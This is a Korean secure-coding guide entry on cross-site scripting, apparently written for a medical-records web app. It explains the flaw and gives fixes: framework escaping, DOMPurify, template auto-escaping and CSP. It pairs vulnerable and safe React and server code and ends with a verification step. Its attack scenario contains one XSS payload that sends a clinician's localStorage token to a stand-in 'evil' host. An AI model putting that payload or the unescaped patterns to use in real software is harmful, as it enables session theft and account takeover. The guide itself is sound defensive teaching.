# 1-4 크로스사이트 스크립트(XSS)

## 무엇이 문제인가
검증되지 않은 값을 HTML 로 그대로 출력하면, 값에 섞인 스크립트가 다른 사용자의 브라우저에서 실행됩니다.

## 공격 시나리오
의료진 메모·환자 이름에 `<img src=x onerror=fetch('https://evil/?c='+localStorage.token)>` 를 저장하면, 이를 보는 의료진의 인증 토큰이 탈취되어 계정이 도용됩니다.

## 조치 방법
1. 프레임워크의 자동 이스케이프를 그대로 씁니다(React `{값}`, Vue `{{ }}`, Angular 보간).
2. HTML 을 꼭 넣어야 하면 **DOMPurify** 로 정제한 뒤 넣습니다.
   - React `dangerouslySetInnerHTML`, Vue `v-html`, Svelte `{@html}`, Angular `bypassSecurityTrustHtml`, DOM `innerHTML`
3. 서버가 HTML 을 만들 때는 템플릿 엔진 자동 이스케이프를 쓰고, 문자열 연결로 HTML 을 만들지 않습니다. API 는 JSON 으로 응답합니다.
4. CSP(Content-Security-Policy) 헤더로 인라인 스크립트를 막아 피해를 줄입니다(EXT-HEADERS 가이드 참고).

## 취약한 코드 → 안전한 코드
```tsx
// 취약
<div dangerouslySetInnerHTML={{ __html: note.body }} />

// 안전 1: 텍스트로 출력
<div>{note.body}</div>

// 안전 2: HTML 이 필요하면 정제
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(note.body) }} />
```
```ts
// 서버 — 취약: res.send('<h1>Hello ' + name + '</h1>')
// 안전: JSON 응답 또는 이스케이프
return { greeting: `Hello ${name}` };
```

## 조치 확인
재진단 후 `<script>alert(1)</script>` 같은 값을 넣어 화면에 글자 그대로 보이는지 확인합니다.

## 참고
- CWE-79: https://cwe.mitre.org/data/definitions/79.html
- OWASP XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- 행정안전부·KISA 「소프트웨어 보안약점 진단가이드」(2021), KISA 「JavaScript 시큐어코딩 가이드」(2022)
